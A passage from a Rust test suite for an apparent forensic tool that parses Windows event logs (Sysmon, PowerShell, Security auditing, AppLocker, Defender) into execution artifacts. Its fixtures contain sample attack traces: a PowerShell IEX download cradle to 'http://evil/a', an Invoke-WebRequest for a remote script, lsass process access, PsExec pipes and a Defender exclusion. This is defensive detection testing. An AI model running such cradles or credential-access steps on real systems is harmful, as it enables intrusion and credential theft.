            r##"{{"Event":{{{},"EventData":{{"ProcessId":4120,"Image":"C:\\Windows\\System32\\cmd.exe","CommandLine":"cmd /c whoami","User":"LAB\\bob","IntegrityLevel":"Medium","ParentProcessId":900,"ParentImage":"C:\\Windows\\explorer.exe"}}}}}}"##,
            system("Microsoft-Windows-Sysmon", 1, "")
        );
        let e = extract_event(&sysmon).unwrap();
        assert_eq!(e.artifact, "evtx:sysmon:1");
        assert_eq!(e.pid, 4120);
        assert_eq!(e.processname, "C:\\Windows\\System32\\cmd.exe");
        assert_eq!(e.parentprocessname, "C:\\Windows\\explorer.exe");
        assert_eq!(e.subject_username, "LAB\\bob");
        // the integrity level is not a user: it is kept for the hunt, not in a user column
        assert_eq!(e.target_username, "");
        assert_eq!(e.meta.as_ref().unwrap().integrity, "Medium");

        let ps = format!(
            r##"{{"Event":{{{},"EventData":{{"MessageNumber":1,"MessageTotal":1,"ScriptBlockText":"IEX (New-Object Net.WebClient).DownloadString('http://evil/a')","ScriptBlockId":"abc","Path":""}}}}}}"##,
            system("Microsoft-Windows-PowerShell", 4104, r##","Security":{"#attributes":{"UserID":"S-1-5-18"}}"##)
        );
        let e = extract_event(&ps).unwrap();
        assert_eq!(e.artifact, "evtx:powershell:4104");
        assert_eq!(e.processname, "PowerShell ScriptBlock");
        assert_eq!(e.subject_username, "NT AUTHORITY\\SYSTEM");
        assert!(e.commandline.as_deref().unwrap().starts_with("IEX"));
        assert_eq!(e.pid, 5544);
    }

    #[test]
    fn test_taskscheduler_userdata_and_filtering() {
        let ts = format!(
            r##"{{"Event":{{{},"UserData":{{"EventXML":{{"#attributes":{{"xmlns":"x"}},"TaskName":"\\Evil","ActionName":"C:\\Temp\\evil.exe","TaskInstanceId":"{{1}}","EnginePID":4321}}}}}}}}"##,
            system("Microsoft-Windows-TaskScheduler", 200, "")
        );
        let e = extract_event(&ts).unwrap();
        assert_eq!(e.artifact, "evtx:taskscheduler:200");
        assert_eq!(e.processname, "C:\\Temp\\evil.exe");
        assert_eq!(e.pid, 4321);

        // Same id from another provider is not an execution artifact
        let other = format!(r##"{{"Event":{{{},"EventData":{{}}}}}}"##, system("Microsoft-Windows-Kernel-General", 1, ""));
        assert!(extract_event(&other).is_none());
        let logon = format!(r##"{{"Event":{{{},"EventData":{{}}}}}}"##, system("Microsoft-Windows-Security-Auditing", 4624, ""));
        assert!(extract_event(&logon).is_none());
    }

    #[test]
    fn test_4689_and_task_lifecycle() {
        let exit = format!(
            r##"{{"Event":{{{},"EventData":{{"SubjectUserSid":"S-1-5-21-1","SubjectUserName":"bob","SubjectDomainName":"LAB","SubjectLogonId":"0x3e7","Status":"0x0","ProcessId":"0x1e8","ProcessName":"C:\\Windows\\System32\\whoami.exe"}}}}}}"##,
            system("Microsoft-Windows-Security-Auditing", 4689, "")
        );
        let e = extract_event(&exit).unwrap();
        assert_eq!(e.artifact, "evtx:4689");
        assert_eq!(e.pid, 0x1e8);
        assert_eq!(e.processname, "C:\\Windows\\System32\\whoami.exe");
        assert_eq!(e.subject_username, "LAB\\bob");

        let deleted = format!(
            r##"{{"Event":{{{},"EventData":{{"SubjectUserName":"bob","SubjectDomainName":"LAB","TaskName":"\\Updater","TaskContent":"<Task><Actions><Exec><Command>cmd.exe</Command><Arguments>/c evil</Arguments></Exec></Actions></Task>"}}}}}}"##,
            system("Microsoft-Windows-Security-Auditing", 4699, "")
        );
        let e = extract_event(&deleted).unwrap();
        assert_eq!(e.artifact, "evtx:4699");
        assert_eq!(e.processname, "\\Updater");
        assert_eq!(e.commandline.as_deref(), Some("Scheduled task deleted: \\Updater -> cmd.exe /c evil"));
    }

    #[test]
    fn test_log_cleared_1102_and_104() {
        let sec = format!(
            r##"{{"Event":{{{},"UserData":{{"LogFileCleared":{{"#attributes":{{"xmlns":"x"}},"SubjectUserSid":"S-1-5-21-1","SubjectUserName":"bob","SubjectDomainName":"LAB","SubjectLogonId":"0x1"}}}}}}}}"##,
            system("Microsoft-Windows-Eventlog", 1102, "")
        );
        let e = extract_event(&sec).unwrap();
        assert_eq!(e.artifact, "evtx:1102");
        assert_eq!(e.processname, "Security.evtx");
        assert_eq!(e.subject_username, "LAB\\bob");

        let sys = format!(
            r##"{{"Event":{{{},"UserData":{{"LogFileCleared":{{"SubjectUserName":"bob","SubjectDomainName":"LAB","Channel":"Microsoft-Windows-PowerShell/Operational","BackupPath":""}}}}}}}}"##,
            system("Microsoft-Windows-Eventlog", 104, "")
        );
        let e = extract_event(&sys).unwrap();
        assert_eq!(e.artifact, "evtx:104");
        assert_eq!(e.processname, "Microsoft-Windows-PowerShell%4Operational.evtx");
    }

    #[test]
    fn test_4103_context_info() {
        let json = format!(
            r##"{{"Event":{{{},"EventData":{{"ContextInfo":"        Severity = Informational\r\n        Host Name = ConsoleHost\r\n        Host Version = 5.1\r\n        Host Application = C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -nop\r\n        Engine Version = 5.1\r\n        Command Name = Invoke-WebRequest\r\n        Command Type = Cmdlet\r\n        Script Name = \r\n        Command Path = \r\n        User = LAB\\bob\r\n","UserData":"","Payload":"CommandInvocation(Invoke-WebRequest): \"Invoke-WebRequest\"\r\nParameterBinding(Invoke-WebRequest): name=\"Uri\"; value=\"http://evil/a.ps1\"\r\n"}}}}}}"##,
            system("Microsoft-Windows-PowerShell", 4103, "")
        );
        let e = extract_event(&json).unwrap();
        assert_eq!(e.artifact, "evtx:powershell:4103");
        assert_eq!(e.processname, "Invoke-WebRequest");
        assert_eq!(e.subject_username, "LAB\\bob");
        assert_eq!(e.parentprocessname, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe");
        assert!(e.commandline.as_deref().unwrap().contains("http://evil/a.ps1"));
        assert_eq!(e.pid, 5544);
    }

    #[test]
    fn what_a_running_process_did_and_what_was_asked_of_the_host() {
        let ev = |provider: &str, id: u64, data: &str| extract_event(&format!(r##"{{"Event":{{{},"EventData":{}}}}}"##, system(provider, id, ""), data));
        // Sysmon 10: who opened whom
        let e = ev("Microsoft-Windows-Sysmon", 10, r##"{"SourceProcessId":5840,"SourceImage":"C:\\Users\\Public\\p.exe","TargetProcessId":612,"TargetImage":"C:\\Windows\\system32\\lsass.exe","GrantedAccess":"0x1010"}"##).unwrap();
        assert_eq!((e.artifact.as_str(), e.processname.as_str(), e.pid), ("evtx:sysmon:10", "C:\\Users\\Public\\p.exe", 5840));
        assert_eq!(e.commandline.as_deref(), Some("Process opened: C:\\Windows\\system32\\lsass.exe (PID 612), access 0x1010"));
        // Sysmon 3
        let e = ev("Microsoft-Windows-Sysmon", 3, r##"{"ProcessId":3008,"Image":"C:\\a.exe","User":"H\\u","Protocol":"tcp","Initiated":true,"SourceIp":"10.0.0.5","SourcePort":49947,"DestinationIp":"198.51.100.7","DestinationHostname":"","DestinationPort":443}"##).unwrap();
        assert_eq!(e.commandline.as_deref(), Some("Network connection (tcp, outbound): 10.0.0.5:49947 -> 198.51.100.7:443"));
        assert_eq!(e.subject_username, "H\\u");
        // Sysmon 20: a command-line consumer is named after what it runs, a script one after itself
        let e = ev("Microsoft-Windows-Sysmon", 20, r##"{"Operation":"Created","User":"H\\u","Name":" \"upd\"","Type":"Command Line","Destination":" \"C:\\\\Windows\\\\System32\\\\notepad.exe\""}"##).unwrap();
        assert_eq!(e.processname, "C:\\Windows\\System32\\notepad.exe");
        let e = ev("Microsoft-Windows-Sysmon", 20, r##"{"Operation":"Created","User":"H\\u","Name":" \"probe\"","Type":"Script","Destination":" \"var a=1\""}"##).unwrap();
        assert_eq!(e.processname, "probe");
        // 5145: only the pipes of remote execution, and only on IPC$
        let pipe = |name: &str, share: &str| ev("Microsoft-Windows-Security-Auditing", 5145, &format!(r##"{{"SubjectUserName":"samir","SubjectDomainName":"3B","IpAddress":"172.16.66.25","ShareName":"{}","RelativeTargetName":"{}"}}"##, share, name));
        let e = pipe("svcctl", "\\\\\\\\*\\\\IPC$").unwrap();
        assert_eq!((e.artifact.as_str(), e.processname.as_str(), e.subject_username.as_str()), ("evtx:5145", "svcctl", "3B\\samir"));
        assert!(e.commandline.as_deref().unwrap().starts_with("Pipe svcctl opened over SMB from 172.16.66.25"));
        assert!(pipe("PSEXESVC-HOST-1234-stdin", "\\\\\\\\*\\\\IPC$").is_some());
        assert!(pipe("srvsvc", "\\\\\\\\*\\\\IPC$").is_none() && pipe("report.docx", "\\\\\\\\*\\\\Share").is_none() && pipe("svcctl", "\\\\\\\\*\\\\C$").is_none());
        // 4648
        let e = ev("Microsoft-Windows-Security-Auditing", 4648, r##"{"SubjectUserName":"PC01$","SubjectDomainName":"EX","TargetUserName":"adm","TargetDomainName":"EX","TargetServerName":"dc01","ProcessId":"0x704","ProcessName":"C:\\Windows\\System32\\runas.exe","IpAddress":"-"}"##).unwrap();
        assert_eq!((e.processname.as_str(), e.pid, e.target_username.as_str()), ("C:\\Windows\\System32\\runas.exe", 0x704, "EX\\adm"));
        assert_eq!(e.commandline.as_deref(), Some("Logon with explicit credentials as EX\\adm to dc01"));
        // services
        let e = ev("Service Control Manager", 7009, r##"{"param1":"30000","param2":"yagfag"}"##).unwrap();
        assert_eq!((e.processname.as_str(), e.commandline.as_deref()), ("yagfag", Some("Service did not answer the start request within 30000 ms")));
        assert!(ev("Service Control Manager", 7040, r##"{"param1":"BITS","param2":"auto start","param3":"demand start","param4":"BITS"}"##).is_none());
        let e = ev("Service Control Manager", 7040, r##"{"param1":"RemoteRegistry","param2":"disabled","param3":"auto start","param4":"RemoteRegistry"}"##).unwrap();
        assert_eq!(e.commandline.as_deref(), Some("Service start type changed from disabled to auto start"));
        // PowerShell 7 logs under PowerShellCore
        assert_eq!(classify_event("PowerShellCore", 4104).as_deref(), Some("evtx:powershell:4104"));
        // Defender: an exclusion added
        let e = ev("Microsoft-Windows-Windows Defender", 5007, r##"{"Old Value":"","New Value":"HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\TOOLS = 0x0"}"##).unwrap();
        assert_eq!(e.commandline.as_deref(), Some("Defender setting changed: (none) -> HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\TOOLS = 0x0"));
        // a shutdown: the program, the kind, who
        let e = ev("USER32", 1074, r##"{"Data":{"#text":["C:\\Windows\\system32\\shutdown.exe (HOST)","HOST","No title for this reason could be found","0x800000ff","restart","","HOST\\adm"]}}"##).unwrap();
        assert_eq!((e.processname.as_str(), e.subject_username.as_str()), ("C:\\Windows\\system32\\shutdown.exe", "HOST\\adm"));
    }

    #[test]
    fn test_applocker_defender_shell_core() {
        let al = format!(
            r##"{{"Event":{{{},"UserData":{{"RuleAndFileData":{{"PolicyName":"EXE","RuleId":"{{1}}","RuleName":"Block Temp","RuleSddl":"D:","TargetUser":"S-1-5-18","TargetProcessId":4242,"FilePath":"%OSDRIVE%\\TEMP\\X.EXE","FileHash":"AA","Fqbn":"-"}}}}}}}}"##,
            system("Microsoft-Windows-AppLocker", 8004, "")
        );
        let e = extract_event(&al).unwrap();
        assert_eq!(e.artifact, "evtx:applocker:8004");
        assert_eq!(e.processname, "%OSDRIVE%\\TEMP\\X.EXE");
        assert_eq!(e.pid, 4242);
        assert_eq!(e.subject_username, "NT AUTHORITY\\SYSTEM");
        assert_eq!(e.commandline.as_deref(), Some("AppLocker blocked by rule 'Block Temp': %OSDRIVE%\\TEMP\\X.EXE"));
        assert_eq!(e.parentprocessname, "", "an unsigned file has `-` for a signer, and the event names no parent");

        // a signed file: who signed it is said after the verdict, and is not a parent
        let signed = format!(
            r##"{{"Event":{{{},"UserData":{{"RuleAndFileData":{{"PolicyName":"EXE","RuleId":"{{1}}","RuleName":"(Default Rule) All files","RuleSddl":"D:","TargetUser":"S-1-5-18","TargetProcessId":812,"FilePath":"%SYSTEM32%\\CONHOST.EXE","FileHash":"BB","Fqbn":"O=MICROSOFT CORPORATION, L=REDMOND, S=WASHINGTON, C=US\\MICROSOFT WINDOWS OPERATING SYSTEM\\CONHOST.EXE\\10.0.14393.0"}}}}}}}}"##,
            system("Microsoft-Windows-AppLocker", 8002, "")
        );
        let e = extract_event(&signed).unwrap();
        assert_eq!(e.artifact, "evtx:applocker:8002");
        assert_eq!(e.processname, "%SYSTEM32%\\CONHOST.EXE");
        assert_eq!(e.parentprocessname, "");
        assert_eq!(
            e.commandline.as_deref(),
            Some("AppLocker allowed by rule '(Default Rule) All files': %SYSTEM32%\\CONHOST.EXE; signed: O=MICROSOFT CORPORATION, L=REDMOND, S=WASHINGTON, C=US\\MICROSOFT WINDOWS OPERATING SYSTEM\\CONHOST.EXE\\10.0.14393.0")
        );

        let def = format!(
            r##"{{"Event":{{{},"EventData":{{"Product Name":"Microsoft Defender Antivirus","Threat Name":"Virus:DOS/EICAR_Test_File","Severity Name":"Severe","Category Name":"Virus","Path":"file:_C:\\Temp\\eicar.com","Detection User":"LAB\\bob","Process Name":"C:\\Windows\\explorer.exe","Action Name":"Quarantine"}}}}}}"##,
            system("Microsoft-Windows-Windows Defender", 1117, "")
        );
        let e = extract_event(&def).unwrap();
        assert_eq!(e.artifact, "evtx:defender:1117");
        assert_eq!(e.processname, "C:\\Windows\\explorer.exe");
        assert_eq!(e.subject_username, "LAB\\bob");
        assert_eq!(
            e.commandline.as_deref(),
            Some("Defender action: Virus:DOS/EICAR_Test_File [Virus] file:_C:\\Temp\\eicar.com -> Quarantine")
        );

        let sc = format!(
            r##"{{"Event":{{{},"EventData":{{"Command":"\"C:\\Program Files\\x\\upd.exe\" /silent"}}}}}}"##,
            system("Microsoft-Windows-Shell-Core", 9707, "")
        );
        let e = extract_event(&sc).unwrap();
        assert_eq!(e.artifact, "evtx:shell:9707");
        assert_eq!(e.processname, "C:\\Program");
        assert_eq!(e.commandline.as_deref(), Some("Run command started: \"C:\\Program Files\\x\\upd.exe\" /silent"));
    }

    #[test]
    fn test_crash_installer_bits_sysmon11() {
        let crash = format!(
            r##"{{"Event":{{{},"EventData":{{"Data":["evil.exe","1.0.0.0","5f3e1a2b","ntdll.dll","10.0.17763.1","9c4d","0xc0000005","0x000000000004f7b0","0x1a2c","0x01d9f0e6c0a1b2c3","C:\\Temp\\evil.exe","C:\\Windows\\SYSTEM32\\ntdll.dll","rep-id","",""]}}}}}}"##,
            system("Application Error", 1000, "")
        );
        let e = extract_event(&crash).unwrap();
        assert_eq!(e.artifact, "evtx:1000");
        assert_eq!(e.processname, "C:\\Temp\\evil.exe");
        assert_eq!(e.pid, 0x1a2c);
        assert!(e.commandline.as_deref().unwrap().contains("exception 0xc0000005"));

        let msi = format!(
            r##"{{"Event":{{{},"EventData":{{"Data":["7-Zip 23.01 (x64 edition)","23.01.00.0","1033","0","Igor Pavlov","(NULL)",""]}}}}}}"##,
            system("MsiInstaller", 1033, "")
        );
        let e = extract_event(&msi).unwrap();
        assert_eq!(e.artifact, "evtx:msi:1033");
        assert_eq!(e.processname, "7-Zip 23.01 (x64 edition)");
        assert_eq!(e.commandline.as_deref(), Some("MSI product installed: 7-Zip 23.01 (x64 edition) 23.01.00.0 (Igor Pavlov) status 0"));

        let bits = format!(
            r##"{{"Event":{{{},"EventData":{{"User":"LAB\\bob","jobTitle":"dl","jobId":"{{9}}","jobOwner":"LAB\\bob","processPath":"C:\\Windows\\System32\\bitsadmin.exe","ProcessId":777}}}}}}"##,
            system("Microsoft-Windows-Bits-Client", 3, "")
        );
        let e = extract_event(&bits).unwrap();
        assert_eq!(e.artifact, "evtx:bits:3");
        assert_eq!(e.processname, "C:\\Windows\\System32\\bitsadmin.exe");
        assert_eq!(e.pid, 777);

        let fc = format!(
            r##"{{"Event":{{{},"EventData":{{"ProcessId":100,"Image":"C:\\Windows\\System32\\cmd.exe","TargetFilename":"C:\\Temp\\drop.exe","CreationUtcTime":"2026-01-01 00:00:00.000","User":"LAB\\bob"}}}}}}"##,
            system("Microsoft-Windows-Sysmon", 11, "")
        );
        let e = extract_event(&fc).unwrap();
        assert_eq!(e.artifact, "evtx:sysmon:11");
        assert_eq!(e.commandline.as_deref(), Some("File created: C:\\Temp\\drop.exe"));

        // Sysmon 7 must not be confused with System 7036 and vice versa
        assert_eq!(classify_event("Microsoft-Windows-Sysmon", 7).as_deref(), Some("evtx:sysmon:7"));
        assert_eq!(classify_event("Service Control Manager", 7036).as_deref(), Some("evtx:7036"));
        assert!(classify_event("Microsoft-Windows-Kernel-General", 1000).is_none());
        assert!(classify_event("Microsoft-Windows-Security-Auditing", 4624).is_none());
    }
    #[test]
    fn an_event_log_is_found_by_its_first_bytes_when_its_name_says_nothing() {
        let root = std::env::temp_dir().join(format!("caarea_evtx_find_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join("logs")).unwrap();
        for (name, bytes) in [
            ("logs/Security.evtx", &b"ElfFile\0...."[..]),
            ("logs/Security.evtx.bak", b"ElfFile\0...."),
            ("logs/Security_evtx", b"ElfFile\0...."),
            ("logs/System.EVTX", b"whatever: the name decides"),
            ("logs/notes.txt", b"ElfFiles are logs"),
            ("logs/chunk.bin", b"ElfChnk\0"),
            ("logs/short", b"Elf"),
        ] {
            std::fs::write(root.join(name), bytes).unwrap();
        }
        let found: Vec<String> = find_evtx_files(&root).iter().map(|f| crate::utils::source_file_name(&root, Path::new(f))).collect();
        assert_eq!(found, vec!["logs/Security.evtx", "logs/Security.evtx.bak", "logs/Security_evtx", "logs/System.EVTX"]);
        assert_eq!(count_evtx_files(&root), 4);
        let _ = std::fs::remove_dir_all(&root);
    }
}
